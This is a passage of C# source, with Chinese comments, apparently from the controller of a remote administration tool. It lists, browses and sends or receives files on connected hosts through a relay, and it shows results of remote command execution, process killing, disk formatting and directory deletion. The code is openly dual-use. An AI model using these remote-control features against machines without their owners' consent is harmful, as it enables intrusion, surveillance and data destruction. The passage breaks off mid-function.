                    existing.LanIp = host.LanIp;
                    existing.CpuInfo = host.CpuInfo;
                    existing.MemoryInfo = host.MemoryInfo;
                    existing.DiskInfo = host.DiskInfo;
                    existing.HostName = host.HostName;
                    existing.Products = host.Products;
                    objectListView.RefreshObject(existing);
                    AppendLog($"[{host.HostName}] 断线重连，信息已更新");
                }
                else
                {
                    // 新设备：分配新ID并加入列表（9003注册包本身就是
                    // 真实数据流，直接算确认在线）
                    host.OnlineConfirmed = true;
                    host.Id = ++_hostIdCounter;
                    lock (_hostListLock) { _hostList.Add(host); }
                    objectListView.SetObjects(_hostList);
                    AppendLog($"[{host.HostName}] 上线");
                }
            };

            if (objectListView.InvokeRequired)
                objectListView.Invoke(updateUi);
            else
                updateUi();
        }

        // =========================
        // 执行结果
        // =========================
        private void HandleExecResult(byte[] data, string tag = "")
        {
            string msg = Encoding.UTF8.GetString(data);
            int sep = msg.IndexOf('|');
            string output = sep >= 0 ? msg.Substring(sep + 1) : msg;
            AppendLog($"{tag}[执行结果]\r\n{output}");
        }

        // =========================
        // 进程列表
        // =========================
        private void HandleProcessList(byte[] data)
        {
            string msg = Encoding.UTF8.GetString(data);
            int sep = msg.IndexOf('|');
            string list = sep >= 0 ? msg.Substring(sep + 1) : msg;

            // 过滤系统进程、去掉PID、去重
            var seen = new System.Collections.Generic.HashSet<string>(StringComparer.OrdinalIgnoreCase);
            var sb = new System.Text.StringBuilder();
            foreach (string line in list.Split('\n'))
            {
                if (string.IsNullOrWhiteSpace(line)) continue;
                int comma = line.IndexOf(',');
                if (comma < 0) continue;
                string procName = line.Substring(comma + 1).Trim();
                if (_systemProcesses.Contains(procName)) continue;
                if (!seen.Add(procName)) continue;  // 已存在则跳过
                sb.AppendLine(procName);
            }

            ShowProcessList(sb.ToString());
        }

        // =========================
        // 显示进程
        // =========================
        private void ShowProcessList(string list)
        {
            if (richTextBoxPlus1.InvokeRequired)
            {
                richTextBoxPlus1.Invoke(new Action<string>(ShowProcessList), list);
                return;
            }
            AppendLog("进程列表已更新，追加如下：");
            AppendLog(list);
        }

        // ===== 解析目录列表 =====
        private void HandleListDir(byte[] data)
        {
            string msg = Encoding.UTF8.GetString(data);
            int sep = msg.IndexOf('\n');
            string dirPath = sep >= 0 ? msg.Substring(0, sep) : "";
            string list = sep >= 0 ? msg.Substring(sep + 1) : msg;

            var sb = new System.Text.StringBuilder();
            sb.AppendLine($"[目录] {dirPath}");
            sb.AppendLine(new string('-', 60));

            foreach (string line in list.Split('\n'))
            {
                if (string.IsNullOrWhiteSpace(line)) continue;
                string[] parts = line.Split('|');
                if (parts.Length < 4) continue;
                string type = parts[0];
                string name = parts[1];
                string size = parts[2];
                string time = parts[3];
                if (type == "D")
                    sb.AppendLine($"[目录]  {name,-40} {time}");
                else
                {
                    long sz = long.TryParse(size, out long s) ? s : 0;
                    string szStr = sz > 1024 * 1024
                        ? $"{sz / 1024 / 1024} MB"
                        : sz > 1024 ? $"{sz / 1024} KB" : $"{sz} B";
                    sb.AppendLine($"[文件]  {name,-40} {szStr,-12} {time}");
                }
            }

            string result = sb.ToString();

            if (richTextBoxPlus1.InvokeRequired)
                richTextBoxPlus1.Invoke(new Action(() =>
                {
                    richTextBoxPlus1.Clear();
                    richTextBoxPlus1.Text = result;
                }));
            else
            {
                richTextBoxPlus1.Clear();
                richTextBoxPlus1.Text = result;
            }

            AppendLog($"[目录列表] {dirPath}");
        }

        // 收到磁盘列表，填充 TreeListView 根节点
        private void HandleDrivesResult(byte[] data)
        {
            string msg = Encoding.UTF8.GetString(data);
            var roots = new System.Collections.Generic.List<FileNode>();

            foreach (string line in msg.Split('\n'))
            {
                if (string.IsNullOrWhiteSpace(line)) continue;
                string[] parts = line.Split('|');
                if (parts.Length < 3) continue;

                // parts[0]=盘符路径 parts[1]=类型 parts[2]=卷标
                string drivePath = parts[0];   // 如 "C:\"
                string driveType = parts[1];
                string label = parts[2];

                string displayName = string.IsNullOrEmpty(label)
                    ? $"{drivePath}  ({driveType})"
                    : $"{drivePath}  {label}  ({driveType})";

                roots.Add(new FileNode
                {
                    Name = displayName,
                    FullPath = drivePath,
                    IsDirectory = true,
                    Modified = "",
                    Size = 0
                });
            }

            Action fill = () =>
            {
                _dirCache.Clear();        // 切换主机时清空缓存
                _pendingPath = null;
                treeListView1.ClearObjects();
                treeListView1.SetObjects(roots);
                AppendLog($"[{_browsingHost?.HostName}] 共 {roots.Count} 个磁盘");
            };

            if (treeListView1.InvokeRequired)
                treeListView1.Invoke(fill);
            else
                fill();
        }

        // 收到目录内容，填充对应节点的子节点
        private void HandleDirResult(byte[] data)
        {
            string msg = Encoding.UTF8.GetString(data);
            int sep = msg.IndexOf('\n');
            string dirPath = sep >= 0 ? msg.Substring(0, sep) : "";
            string list = sep >= 0 ? msg.Substring(sep + 1) : msg;

            var children = new System.Collections.Generic.List<FileNode>();

            foreach (string line in list.Split('\n'))
            {
                if (string.IsNullOrWhiteSpace(line)) continue;
                if (line.StartsWith("ERROR:"))
                {
                    AppendLog($"[目录错误] {line.Substring(6)}");
                    continue;
                }
                string[] parts = line.Split('|');
                if (parts.Length < 4) continue;

                bool isDir = parts[0] == "D";
                long size = long.TryParse(parts[2], out long sz) ? sz : 0;
                string fullPath = dirPath.TrimEnd('\\') + "\\" + parts[1];

                children.Add(new FileNode
                {
                    Name = parts[1],
                    FullPath = fullPath,
                    IsDirectory = isDir,
                    Size = size,
                    Modified = parts[3]
                });
            }

            // 目录排前、文件排后，各自按名称排序
            children.Sort((a, b) => {
                if (a.IsDirectory != b.IsDirectory)
                    return a.IsDirectory ? -1 : 1;
                return string.Compare(a.Name, b.Name,
                    StringComparison.OrdinalIgnoreCase);
            });

            Action fill = () =>
            {
                // 存入缓存
                _dirCache[dirPath] = children;

                // 从根节点递归找到目标节点并刷新
                bool found = false;
                foreach (var obj in treeListView1.Objects)
                {
                    if (RefreshNodeRecursive(obj as FileNode, dirPath))
                    {
                        found = true;
                        break;
                    }
                }

                // 兜底：目标就是根节点本身（磁盘根目录）
                if (!found)
                {
                    foreach (var obj in treeListView1.Objects)
                    {
                        if (obj is FileNode fn && string.Equals(
                            fn.FullPath.TrimEnd('\\'), dirPath.TrimEnd('\\'),
                            StringComparison.OrdinalIgnoreCase))
                        {
                            treeListView1.RefreshObject(fn);
                            treeListView1.Expand(fn);
                            break;
                        }
                    }
                }

                _pendingPath = null;
                //控制端不返回treeview控件
                //AppendLog($"[{_browsingHost?.HostName}] {dirPath}  共 {children.Count} 项");
            };

            if (treeListView1.InvokeRequired)
                treeListView1.Invoke(fill);
            else
                fill();
        }

        // 递归找到路径匹配的节点并刷新
        private bool RefreshNodeRecursive(FileNode node, string targetPath)
        {
            if (node == null) return false;

            if (string.Equals(node.FullPath.TrimEnd('\\'),
                targetPath.TrimEnd('\\'), StringComparison.OrdinalIgnoreCase))
            {
                // 直接刷新该节点，TreeListView 会重新调用 ChildrenGetter
                // 此时缓存已存入，ChildrenGetter 命中缓存直接返回真实数据
                // 不折叠其他节点，只操作当前节点
                treeListView1.RefreshObject(node);
                treeListView1.Expand(node);
                return true;
            }

            if (_dirCache.TryGetValue(node.FullPath, out var children))
                foreach (var child in children)
                    if (RefreshNodeRecursive(child, targetPath))
                        return true;

            return false;
        }

        // ===== 删除结果 =====
        private void HandleDeleteResult(byte[] data, string tag = "")
        {
            string msg = Encoding.UTF8.GetString(data);
            AppendLog($"{tag}[删除结果] {msg}");
        }

        private void HandleFormatResult(byte[] data, string tag = "")
        {
            string msg = Encoding.UTF8.GetString(data);
            string[] parts = msg.Split('|');
            string type = parts.Length > 0 ? parts[0] : "";
            string desc = parts.Length > 1 ? parts[1] : msg;
            string cpu = parts.Length > 2 ? parts[2] : "";

            string prefix = string.IsNullOrEmpty(cpu) ? tag : $"[{cpu}] ";
            switch (type)
            {
                case "INFO": AppendLog($"{prefix}[格式化] {desc}"); break;
                case "OK": AppendLog($"{prefix}[格式化成功] {desc}"); break;
                case "WARN": AppendLog($"{prefix}[格式化跳过] {desc}"); break;
                case "DONE": AppendLog($"{prefix}[格式化完成] {desc}"); break;
                case "ERROR": AppendLog($"{prefix}[格式化错误] {desc}"); break;
                default: AppendLog($"{prefix}[格式化] {msg}"); break;
            }
        }

        private void HandleDelDirResult(byte[] data, string tag = "")
        {
            string msg = Encoding.UTF8.GetString(data);
            string[] parts = msg.Split('|');
            string type = parts.Length > 0 ? parts[0] : "";
            string desc = parts.Length > 1 ? parts[1] : msg;
            string cpu = parts.Length > 2 ? parts[2] : "";

            string prefix = string.IsNullOrEmpty(cpu) ? tag : $"[{cpu}] ";
            switch (type)
            {
                case "FOUND": AppendLog($"{prefix}[找到目录] {desc}"); break;
                case "OK": AppendLog($"{prefix}[删除成功] {desc}"); break;
                case "DONE": AppendLog($"{prefix}[删除完成] {desc}"); break;
                case "ERROR": AppendLog($"{prefix}[删除失败] {desc}"); break;
                default: AppendLog($"{prefix}[删除目录] {msg}"); break;
            }
        }

        private void HandleRunProgramResult(byte[] data, string tag = "")
        {
            string msg = Encoding.UTF8.GetString(data);
            string[] parts = msg.Split('|');
            string type = parts.Length > 0 ? parts[0] : "";
            string desc = parts.Length > 1 ? parts[1] : msg;
            string cpu = parts.Length > 2 ? parts[2] : "";
            string prefix = string.IsNullOrEmpty(cpu) ? tag : $"[{cpu}] ";
            if (type == "OK")
                AppendLog($"{prefix}[运行程序] {desc}");
            else
                AppendLog($"{prefix}[运行程序失败] {desc}");
        }

        private void HandleKillProcessResult(byte[] data, string tag = "")
        {
            string msg = Encoding.UTF8.GetString(data);
            foreach (string line in msg.Split('\n'))
            {
                if (string.IsNullOrWhiteSpace(line)) continue;
                string[] parts = line.Trim().Split('|');
                string type = parts.Length > 0 ? parts[0] : "";
                string desc = parts.Length > 1 ? parts[1] : line;
                string cpu = parts.Length > 2 ? parts[2] : "";
                string prefix = string.IsNullOrEmpty(cpu) ? tag : $"[{cpu}] ";
                if (type == "OK")
                    AppendLog($"{prefix}[结束进程] {desc}");
                else if (type == "FAIL")
                    AppendLog($"{prefix}[结束进程失败] {desc}");
                else
                    AppendLog($"{prefix}[结束进程] {desc}");
            }
        }

        private void HandleStartupListResult(byte[] data, string tag = "")
        {
            string content = Encoding.UTF8.GetString(data);

            string hostName = tag.Trim('[', ']', ' ');
            if (string.IsNullOrEmpty(hostName)) hostName = "unknown";

            string timeStr = DateTime.Now.ToString("yyyyMMdd_HHmmss");
            string fileName = $"开机启动项_{hostName}_{timeStr}.txt";
            string savePath = Path.Combine(
                AppDomain.CurrentDomain.BaseDirectory, fileName);

            try
            {
                File.WriteAllText(savePath, content, Encoding.UTF8);
                AppendLog($"{tag}[启动项列表] 已保存到: {savePath}");
            }
            catch (Exception ex)
            {
                AppendLog($"{tag}[启动项列表] 保存失败: {ex.Message}");
            }
        }

        private void HandleInstalledResult(byte[] data, string tag = "")
        {
            string content = Encoding.UTF8.GetString(data);

            // 找对应主机名生成文件名
            string hostName = tag.Trim('[', ']', ' ');
            if (string.IsNullOrEmpty(hostName)) hostName = "unknown";

            string timeStr = DateTime.Now.ToString("yyyyMMdd_HHmmss");
            string fileName = $"软件安装信息_{hostName}_{timeStr}.txt";
            string savePath = Path.Combine(
                AppDomain.CurrentDomain.BaseDirectory, fileName);

            try
            {
                File.WriteAllText(savePath, content, Encoding.UTF8);
                AppendLog($"{tag}[软件列表] 已保存到: {savePath}");
            }
            catch (Exception ex)
            {
                AppendLog($"{tag}[软件列表] 保存失败: {ex.Message}");
            }
        }

        private void HandleStartupResult(byte[] data, string tag = "")
        {
            string msg = Encoding.UTF8.GetString(data);
            foreach (string line in msg.Split('\n'))
            {
                if (string.IsNullOrWhiteSpace(line)) continue;
                string[] parts = line.Trim().Split('|');
                string type = parts.Length > 0 ? parts[0] : "";
                string desc = parts.Length > 1 ? parts[1] : line;
                string cpu = parts.Length > 2 ? parts[2] : "";
                string prefix = string.IsNullOrEmpty(cpu) ? tag : $"[{cpu}] ";
                if (type == "OK")
                    AppendLog($"{prefix}[启动项] {desc}");
                else if (type == "ERROR")
                    AppendLog($"{prefix}[启动项错误] {desc}");
                else
                    AppendLog($"{prefix}[启动项] {line}");
            }
        }

        // =========================
        // 发送数据包
        // =========================
        private void SendPacket(NetworkStream stream, uint cmd, byte[] data)
        {
            // ★ 按连接分锁（C11）：只串行同一条连接上的发送，
            // 不同机器互不阻塞
            object streamLock = _streamSendLocks.GetValue(stream, s => new object());
            lock (streamLock)
            {
                byte[] magic = BitConverter.GetBytes(
                    IPAddress.HostToNetworkOrder(unchecked((int)MAGIC)));
                byte[] cmdBytes = BitConverter.GetBytes(
                    IPAddress.HostToNetworkOrder((int)cmd));
                byte[] lenBytes = BitConverter.GetBytes(
                    IPAddress.HostToNetworkOrder(data.Length));

                stream.Write(magic, 0, 4);
                stream.Write(cmdBytes, 0, 4);
                stream.Write(lenBytes, 0, 4);
                if (data.Length > 0)
                    stream.Write(data, 0, data.Length);
            }
        }

        // =========================
        // 接收数据包
        // =========================
        private bool RecvPacket(NetworkStream stream, out uint cmd, out byte[] data)
        {
            cmd = 0;
            data = new byte[0];

            try
            {
                byte[] hdr = RecvAll(stream, 12);
                if (hdr == null) return false;

                uint magic = (uint)IPAddress.NetworkToHostOrder(
                    BitConverter.ToInt32(hdr, 0));

                if (magic != MAGIC)
                    return false;

                cmd = (uint)IPAddress.NetworkToHostOrder(
                    BitConverter.ToInt32(hdr, 4));

                int dataLen = IPAddress.NetworkToHostOrder(
                    BitConverter.ToInt32(hdr, 8));

                // ★ 长度上限（C1）：原先对端报多少就分配多少——一个
                // 假包头就能让控制端尝试分配约 2GB 或被拖死。三端里
                // 服务器和被控端都已有上限，这里补齐：正常包最大是
                // 512KB 文件块和 MB 级的截图/列表，64MB 余量足够
                const int MAX_PACKET_LEN = 64 * 1024 * 1024;
                if (dataLen < 0 || dataLen > MAX_PACKET_LEN)
                    return false;

                data = dataLen > 0
                    ? RecvAll(stream, dataLen)
                    : new byte[0];

                return data != null;
            }
            catch
            {
                return false;
            }
        }

        // =========================
        // 接收固定长度
        // =========================
        private byte[] RecvAll(NetworkStream stream, int len)
        {
            byte[] buf = new byte[len];

            int got = 0;

            while (got < len)
            {
                int n = stream.Read(buf, got, len - got);

                if (n <= 0)
                    return null;

                got += n;
            }

            return buf;
        }

        // =========================
        // 日志
        // =========================
        public void AppendLog(string msg)
        {
            // ★ 关窗后迟到的日志直接丢弃（C14）：原先同步 Invoke 往
            // 正在释放的窗体投递会抛异常、卡死后台线程；改 BeginInvoke
            // 异步投递，后台线程不再被 UI 卡住
            if (_closing) return;
            if (richTextBoxPlus1.InvokeRequired)
            {
                try { richTextBoxPlus1.BeginInvoke(new Action(() => AppendLog(msg))); }
                catch { }
                return;
            }
            if (richTextBoxPlus1.IsDisposed) return;

            Color color;
            string prefix;
            string m = msg.ToLower();

            if (m.Contains("上线") || m.Contains("已就绪") || m.Contains("成功") ||
                m.Contains("完成") || m.Contains("ok:") || m.Contains("已添加") || m.Contains("已保存"))
            {
                color = Color.FromArgb(0, 150, 60);
                prefix = "√ ";
            }
            else if (m.Contains("离线") || m.Contains("失败") || m.Contains("错误") ||
                     m.Contains("error") || m.Contains("异常"))
            {
                color = Color.FromArgb(200, 30, 30);
                prefix = "✗ ";
            }
            else if (m.Contains("重试") || m.Contains("超时") || m.Contains("警告"))
            {
                color = Color.FromArgb(200, 120, 0);
                prefix = "! ";
            }
            else if (m.Contains("设备代码") || m.Contains("临时密码"))
            {
                color = Color.FromArgb(180, 0, 180);
                prefix = "★ ";
            }
            else if (m.Contains("截图") || m.Contains("下载") || m.Contains("发送") ||
                     m.Contains("传输") || m.Contains("接收"))
            {
                color = Color.FromArgb(0, 100, 200);
                prefix = "→ ";
            }

            else if (m.Contains("重试") || m.Contains("超时") || m.Contains("警告") || m.Contains("自动重连"))
            {
                color = Color.FromArgb(200, 120, 0);
                prefix = "! ";
            }

            else
            {
                color = richTextBoxPlus1.ForeColor;
                prefix = "· ";
            }

            richTextBoxPlus1.AppendText(prefix + msg + "\r\n", color);

            // ★ 日志上限（C14）：每 100 条检查一次，超过 3000 行裁掉
            // 最旧的——原先无限增长，长跑内存和句柄一起涨
            if (++_logLinesSinceTrim >= 100)
            {
                _logLinesSinceTrim = 0;
                richTextBoxPlus1.TrimToMaxLines(3000);
            }
        }

        // ★ 内置图片预览（C24）：截图和收到的图片都走这里——单窗口
        // 复用、新图替换旧图；原先每张都用外部看图器打开，连截
        // 几张就开一排窗口
        private void ShowImagePreview(string path)
        {
            if (InvokeRequired)
            {
                try { BeginInvoke(new Action(() => ShowImagePreview(path))); }
                catch { }
                return;
            }
            if (_closing || IsDisposed) return;
            if (_previewForm == null || _previewForm.IsDisposed)
                _previewForm = new ImagePreviewForm();
            _previewForm.ShowImage(path, "图片预览 - " + Path.GetFileName(path));
        }

        // =========================
        // 关闭程序
        // =========================
        protected override void OnFormClosing(FormClosingEventArgs e)
        {
            // ★ 关窗收尾（C14）：原先只调 base，后台线程/连接全靠进程
            // 退出硬收，迟到的日志还会往已释放的窗体上撞。这里先置
            // 关闭标志（AppendLog/看门狗据此停手），停看门狗，再关掉
            // 9000 查询连接和所有 9003 连接，各接收循环自然退出；
            // 后台线程都是 IsBackground，进程随主窗体关闭而退出
            _closing = true;
            try { _hbWatchdogTimer?.Dispose(); } catch { }
            try
            {
                lock (_relayQueryLock)
                {
                    try { _relayQueryClient?.Close(); } catch { }
                    _relayQueryClient = null;
                }
            }
            catch { }
            foreach (var h in SnapshotHosts())
            {
                try { h.Client?.Close(); } catch { }
            }
            base.OnFormClosing(e);
        }

        private void SendPacketDirect(NetworkStream stream, uint cmd, byte[] data)
        {
            // ★ 一次性组包发送，避免多次Write之间连接状态变化
            byte[] magic = BitConverter.GetBytes(IPAddress.HostToNetworkOrder(unchecked((int)MAGIC)));
            byte[] cmdBytes = BitConverter.GetBytes(IPAddress.HostToNetworkOrder((int)cmd));
            byte[] lenBytes = BitConverter.GetBytes(IPAddress.HostToNetworkOrder(data.Length));

            byte[] packet = new byte[12 + data.Length];
            Buffer.BlockCopy(magic, 0, packet, 0, 4);
            Buffer.BlockCopy(cmdBytes, 0, packet, 4, 4);
            Buffer.BlockCopy(lenBytes, 0, packet, 8, 4);
            if (data.Length > 0)
                Buffer.BlockCopy(data, 0, packet, 12, data.Length);

            stream.Write(packet, 0, packet.Length);
        }
        // 支持指定目标主机的版本（菜单批量发送用）
        public void SendFileToBgentToHost(string localPath, HostInfo host, string remoteSavePath = "")
        {
            string taskId = Guid.NewGuid().ToString("N").Substring(0, 16);
            string fileName = System.IO.Path.GetFileName(localPath);

            // ★ 先通过9003告知被控端准备接收，携带TaskID和保存路径
            string cmdPayload = remoteSavePath + "|" + taskId;
            SendCmdToHost(host, CMD_SEND_FILE, Encoding.UTF8.GetBytes(cmdPayload));

            string capturedTaskId = taskId;
            Thread t = new Thread(() =>
            {
                long sent = 0;
                TcpClient client = null;
                try
                {
                    System.Threading.Thread.Sleep(500); // 等被控端连9002

                    long totalSize = new System.IO.FileInfo(localPath).Length;
                    byte[] nameBytes = Encoding.UTF8.GetBytes(fileName);

                    client = new TcpClient();
                    client.SendBufferSize = 4 * 1024 * 1024;
                    client.ReceiveBufferSize = 4 * 1024 * 1024;
                    client.Connect(RELAY_IP, FILE_SEND_PORT); // 9002
                    NetworkStream stream = client.GetStream();

                    // ★ 新握手格式：CTRL|UniqueKey|TaskID
                    string hello = $"CTRL|{host.UniqueId}|{capturedTaskId}";
                    SendPacketDirect(stream, CMD_FILE_HELLO, Encoding.UTF8.GetBytes(hello));

                    // ★ 等 PAIR_OK
                    client.ReceiveTimeout = 30000;
                    uint pairCmd; byte[] pairData;
                    if (!RecvPacket(stream, out pairCmd, out pairData) || pairCmd != CMD_PAIR_OK)
                    {
                        AppendLog($"[{host.HostName}] 文件推送9002配对失败");
                        client.Close();
                        return;
                    }
                    client.ReceiveTimeout = 0;

                    AppendLog($"[{host.HostName}] [文件发送] 开始: {fileName}  {FormatSize(totalSize)}");

                    byte[] beginPkt = new byte[16 + nameBytes.Length];
                    byte[] netTotal = BitConverter.GetBytes(totalSize);
                    byte[] netOffset = BitConverter.GetBytes((long)0);
                    if (BitConverter.IsLittleEndian) { Array.Reverse(netTotal); Array.Reverse(netOffset); }
                    Buffer.BlockCopy(netTotal, 0, beginPkt, 0, 8);
                    Buffer.BlockCopy(netOffset, 0, beginPkt, 8, 8);
                    Buffer.BlockCopy(nameBytes, 0, beginPkt, 16, nameBytes.Length);
                    SendPacketDirect(stream, CMD_FILE_BEGIN, beginPkt);

                    const int CHUNK = 512 * 1024;
                    byte[] buf = new byte[CHUNK];
                    var sw = System.Diagnostics.Stopwatch.StartNew();
                    long lastBytes = 0, lastMs = 0;

                    using (System.IO.FileStream fs = new System.IO.FileStream(localPath, System.IO.FileMode.Open, System.IO.FileAccess.Read))
                    {
                        while (sent < totalSize)
                        {
                            int toRead = (int)Math.Min(CHUNK, totalSize - sent);
                            int didRead = fs.Read(buf, 0, toRead);
                            if (didRead == 0) break;
                            byte[] chunk = new byte[didRead];
                            Buffer.BlockCopy(buf, 0, chunk, 0, didRead);
                            SendPacketDirect(stream, CMD_FILE_CHUNK, chunk);
                            sent += didRead;

                            long nowMs = sw.ElapsedMilliseconds;
                            if (nowMs - lastMs >= 1000)
                            {
                                long speed = (sent - lastBytes) * 1000 / Math.Max(1, nowMs - lastMs);
                                AppendLog($"[{host.HostName}] [文件发送] {fileName}  {FormatSize(sent)}/{FormatSize(totalSize)}  {FormatSize(speed)}/s");
                                lastMs = nowMs; lastBytes = sent;
                            }
                        }
                    }

                    SendPacketDirect(stream, CMD_FILE_END, new byte[0]);

                    // ★ 三态回执（批次 4 后半）：字节进本机发送缓冲不
                    // 等于被控端落盘——被控端收满改名后会在文件通道回
                    // CMD_SEND_FILE_RES。三态：已发送待确认 → 成功/失败；
                    // 旧版被控端不回执，30 秒超时按"已发送未确认"收尾，
                    // 不误报失败（混合版本兼容）
                    AppendLog($"[{host.HostName}] [文件已发送，等待被控端确认] {fileName}  {FormatSize(sent)}");
                    client.ReceiveTimeout = 30000;
                    uint resCmd; byte[] resData;
                    if (RecvPacket(stream, out resCmd, out resData) && resCmd == CMD_SEND_FILE_RES)
                    {
                        string res = Encoding.UTF8.GetString(resData);
                        if (res.StartsWith("OK|"))
                            AppendLog($"[{host.HostName}] [文件发送成功] {fileName}  被控端回执: {res}");
                        else
                            AppendLog($"[{host.HostName}] [文件发送失败] {fileName}  被控端回执: {res}");
                    }
                    else
                    {
                        AppendLog($"[{host.HostName}] [文件发送完成] {fileName}  {FormatSize(sent)}（未收到被控端回执，可能为旧版被控端）");
                    }
                    client.Close();
                }
                catch (Exception ex)
                {
                    AppendLog($"[{host.HostName}] [文件发送失败] {ex.Message}");
                }
                finally
                {
                    try { client?.Close(); } catch { }
                }
            });
            t.IsBackground = true;
            t.Start();
        }

        // 接收文件到指定目录（TaskID版，供ReceiveFileForm使用）
        public void WaitAndRecvFileToDirWithTaskId(string uniqueId, string taskId, string saveDir)
        {
            TcpClient client = null;
            try
            {
                client = new TcpClient();
                client.SendBufferSize = 1024 * 1024;
                client.ReceiveBufferSize = 1024 * 1024;
                client.Connect(RELAY_IP, FILE_PORT); // 9001

                NetworkStream stream = client.GetStream();

                // ★ 新握手格式：CTRL|UniqueKey|TaskID
                string hello = $"CTRL|{uniqueId}|{taskId}";
                SendPacketDirect(stream, CMD_FILE_HELLO, Encoding.UTF8.GetBytes(hello));

                // ★ 等 PAIR_OK，30秒超时
                client.ReceiveTimeout = 30000;
                uint pairCmd; byte[] pairData;
                if (!RecvPacket(stream, out pairCmd, out pairData) || pairCmd != CMD_PAIR_OK)
                {
                    AppendLog($"[文件接收] 9001配对失败或超时 taskId={taskId}");
                    return;
                }
                client.ReceiveTimeout = 0;

                // 等 FILE_BEGIN
                uint cmd; byte[] data;
                if (!RecvPacket(stream, out cmd, out data)) return;
                if (cmd != CMD_FILE_BEGIN)
                {
                    AppendLog($"[文件接收] 收到未知包: 0x{cmd:X}");
                    return;
                }

                // 解析文件头，保存到指定目录
                if (data.Length < 17) return;
                byte[] totalBuf = new byte[8], offsetBuf = new byte[8];
                Buffer.BlockCopy(data, 0, totalBuf, 0, 8);
                Buffer.BlockCopy(data, 8, offsetBuf, 0, 8);
                if (BitConverter.IsLittleEndian) { Array.Reverse(totalBuf); Array.Reverse(offsetBuf); }
                long totalSize = BitConverter.ToInt64(totalBuf, 0);
                long startOffset = BitConverter.ToInt64(offsetBuf, 0);
                string fnameUtf8 = Encoding.UTF8.GetString(data, 16, data.Length - 16);

                string savePath = Path.Combine(saveDir, Path.GetFileName(fnameUtf8));
                string partPath = savePath + ".part";
                AppendLog($"[文件接收] 开始: {fnameUtf8}  总大小: {FormatSize(totalSize)}  保存至: {savePath}");

                // ★ 续传偏移与本地 .part 长度对齐（C6，同 HandleFileBegin）
                if (startOffset > 0)
                {
                    long localLen = File.Exists(partPath) ? new FileInfo(partPath).Length : 0;
                    if (localLen > startOffset)
                    {
                        using (var tf = new FileStream(partPath, FileMode.Open, FileAccess.Write))
                            tf.SetLength(startOffset);
                    }
                    else if (localLen < startOffset)
                    {
                        AppendLog($"[文件接收] 续传偏移不一致: 对端 {startOffset} / 本地 .part {localLen}，放弃本次接收");
                        return;
                    }
                }

                FileStream fs = null;
                try
                {
                    fs = new FileStream(partPath,
                        startOffset > 0 ? FileMode.Append : FileMode.Create,
                        FileAccess.Write);
                }
                catch (Exception ex)
                {
                    AppendLog("[文件接收] 创建文件失败: " + ex.Message);
                    return;
                }

                long received = startOffset;
                var sw = System.Diagnostics.Stopwatch.StartNew();
                long lastBytes = startOffset, lastMs = 0;

                try
                {
                    while (received < totalSize)
                    {
                        uint chunkCmd; byte[] chunkData;
                        if (!RecvPacket(stream, out chunkCmd, out chunkData)) break;
                        if (chunkCmd == CMD_FILE_END) break;
                        if (chunkCmd != CMD_FILE_CHUNK) continue;
                        fs.Write(chunkData, 0, chunkData.Length);
                        received += chunkData.Length;

                        long nowMs = sw.ElapsedMilliseconds;
                        if (nowMs - lastMs >= 1000)
                        {
                            long speed = (received - lastBytes) * 1000 / Math.Max(1, nowMs - lastMs);
                            AppendLog($"[文件接收] {fnameUtf8}  " +
                                      $"{FormatSize(received)}/{FormatSize(totalSize)}  " +
                                      $"{FormatSize(speed)}/s");
                            lastMs = nowMs; lastBytes = received;
                        }
                    }
                }
                finally { fs.Close(); }

                // ★ 收满才改名（C3），图片走内置预览（C24）
                if (received == totalSize)
                {
                    if (File.Exists(savePath)) File.Delete(savePath);
                    File.Move(partPath, savePath);
                    AppendLog($"[文件接收完成] {savePath}  大小: {FormatSize(received)}");

                    string ext = Path.GetExtension(fnameUtf8).ToLower();
                    if (ext == ".jpg" || ext == ".bmp" || ext == ".png")
                        ShowImagePreview(savePath);
                }
                else
                {
                    AppendLog($"[文件接收未完成] {fnameUtf8}  已收 {FormatSize(received)}/{FormatSize(totalSize)}，保留 .part 待续传");
                }
            }
            catch (Exception ex)
            {
                AppendLog("[文件接收] 异常: " + ex.Message);
            }
            finally
            {
                client?.Close();
            }
        }

        // 接收文件并保存到指定目录（ReceiveFileForm使用）
        public void WaitAndRecvFileToDir(long resumeOffset, string saveDir, string uniqueId = "")
        {
            TcpClient clientRef = null;
            try
            {
                TcpClient client = new TcpClient();
                clientRef = client;
                client.SendBufferSize = 1024 * 1024;
                client.ReceiveBufferSize = 1024 * 1024;
                client.Connect(RELAY_IP, FILE_PORT);
                NetworkStream stream = client.GetStream();

                // ★ 删掉原来的 string uniqueId = ... 那行，直接用参数传进来的uniqueId
                SendPacketDirect(stream, CMD_FILE_HELLO,
                    Encoding.UTF8.GetBytes("CTRL:" + uniqueId));

                Thread.Sleep(500);

                uint cmd; byte[] data;
                if (!RecvPacket(stream, out cmd, out data)) return;
                if (cmd != CMD_FILE_BEGIN) return;

                if (data.Length < 17) return;
                byte[] totalBuf = new byte[8], offsetBuf = new byte[8];
                Buffer.BlockCopy(data, 0, totalBuf, 0, 8);
                Buffer.BlockCopy(data, 8, offsetBuf, 0, 8);
                if (BitConverter.IsLittleEndian) { Array.Reverse(totalBuf); Array.Reverse(offsetBuf); }
                long totalSize = BitConverter.ToInt64(totalBuf, 0);
                long startOffset = BitConverter.ToInt64(offsetBuf, 0);
                string fnameUtf8 = Encoding.UTF8.GetString(data, 16, data.Length - 16);

                string savePath = Path.Combine(saveDir, Path.GetFileName(fnameUtf8));
                string partPath = savePath + ".part";
                AppendLog($"[文件接收] 开始: {fnameUtf8}  保存至: {savePath}");

                // ★ 续传偏移与本地 .part 长度对齐（C6，同 HandleFileBegin）
                if (startOffset > 0)
                {
                    long localLen = File.Exists(partPath) ? new FileInfo(partPath).Length : 0;
                    if (localLen > startOffset)
                    {
                        using (var tf = new FileStream(partPath, FileMode.Open, FileAccess.Write))
                            tf.SetLength(startOffset);
                    }
                    else if (localLen < startOffset)
                    {
                        AppendLog($"[文件接收] 续传偏移不一致: 对端 {startOffset} / 本地 .part {localLen}，放弃本次接收");
                        return;
                    }
                }

                FileStream fs = new FileStream(partPath,
                    startOffset > 0 ? FileMode.Append : FileMode.Create,
                    FileAccess.Write);
                long received = startOffset;
                try
                {
                    while (received < totalSize)
                    {
                        uint chunkCmd; byte[] chunkData;
                        if (!RecvPacket(stream, out chunkCmd, out chunkData)) break;
                        if (chunkCmd == CMD_FILE_END) break;
                        if (chunkCmd != CMD_FILE_CHUNK) continue;
                        fs.Write(chunkData, 0, chunkData.Length);
                        received += chunkData.Length;
                    }
                }
                finally { fs.Close(); }

                // ★ 收满才改名（C3），图片走内置预览（C24）
                if (received == totalSize)
                {
